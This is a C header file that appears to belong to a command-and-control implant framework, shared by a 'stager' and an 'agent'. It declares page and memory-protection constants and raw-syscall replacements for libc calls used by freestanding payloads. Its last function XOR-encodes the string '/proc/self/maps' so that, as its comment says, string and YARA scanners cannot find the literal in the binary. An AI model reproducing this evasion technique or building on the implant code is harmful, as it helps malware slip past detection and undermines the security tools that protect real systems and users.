#ifndef UTIL_UTILS_H
#define UTIL_UTILS_H

/*
 * utils.h — freestanding platform helpers shared by the stager and the agent.
 *
 * Two families live here:
 *   - compile-time mmap/mprotect constants and page helpers, usable anywhere;
 *   - raw-syscall-backed replacements for a handful of libc entry points
 *     (write/close/exit/open/read/mmap/...), implemented in src/freestanding/system.c.
 *
 * The libc replacements are for -nostdlib payloads only. A hosted agent links
 * libc and must not link src/freestanding/system.c; include this header freely for the
 * constants, but link the matching source only in freestanding builds.
 *
 * This header intentionally does not re-export util/strings.h or util/debug.h: include
 * them directly where their symbols are used.
 */

#include <stddef.h>

// Page size for mmap/mprotect alignment (4 KiB on all supported targets).
#ifndef PAGE_SIZE
#define PAGE_SIZE 0x1000
#endif

// Round a byte length up to a whole number of pages.
#define PAGE_ALIGN_UP(x) (((x) + PAGE_SIZE - 1) & ~(size_t)(PAGE_SIZE - 1))

// Memory protection
#define PROT_NONE 0x0
#define PROT_READ 0x1
#define PROT_WRITE 0x2
#define PROT_EXEC 0x4

// Map flags
#define MAP_SHARED 0x01
#define MAP_PRIVATE 0x02
#define MAP_FIXED 0x10
#define MAP_ANONYMOUS 0x20
#define MAP_ANON MAP_ANONYMOUS
#define MAP_FAILED ((void *)-1)

// open() flags
#ifndef O_RDONLY
#define O_RDONLY 0
#endif

// Libc replacements (src/freestanding/system.c). Only for -nostdlib payloads.
long write(int fd, const void *buf, size_t count);
long close(int fd);
void exit(int error_code);
int open(const char *path, int flags, ...);
long read(int fd, void *buf, size_t count);
void *mmap(void *addr, size_t length, int prot, int flags, int fd, long offset);
long munmap(void *addr, size_t length);
long mprotect(void *addr, size_t len, int prot);

// c2_proc_maps_path writes "/proc/self/maps" into buf. The path is decoded from
// an XOR table so the literal does not sit in .rodata for string and YARA
// scanners to match. Returns the path length, or 0 when cap is too small.
static inline size_t c2_proc_maps_path(char *buf, size_t cap) {
  static const volatile unsigned char enc[16] = {
      0x54, 0x0b, 0x09, 0x14, 0x18, 0x54, 0x08, 0x1e,
      0x17, 0x1d, 0x54, 0x16, 0x1a, 0x0b, 0x08, 0x7b};
  size_t i;

  if (buf == NULL || cap < sizeof(enc)) {
    if (buf != NULL && cap != 0) {
      buf[0] = '\0';
    }
    return 0;
  }
  for (i = 0; i < sizeof(enc) - 1; i++) {
    buf[i] = (char)(enc[i] ^ 0x7b);
  }
  buf[sizeof(enc) - 1] = '\0';
  return sizeof(enc) - 1;
}

#endif /* UTIL_UTILS_H */
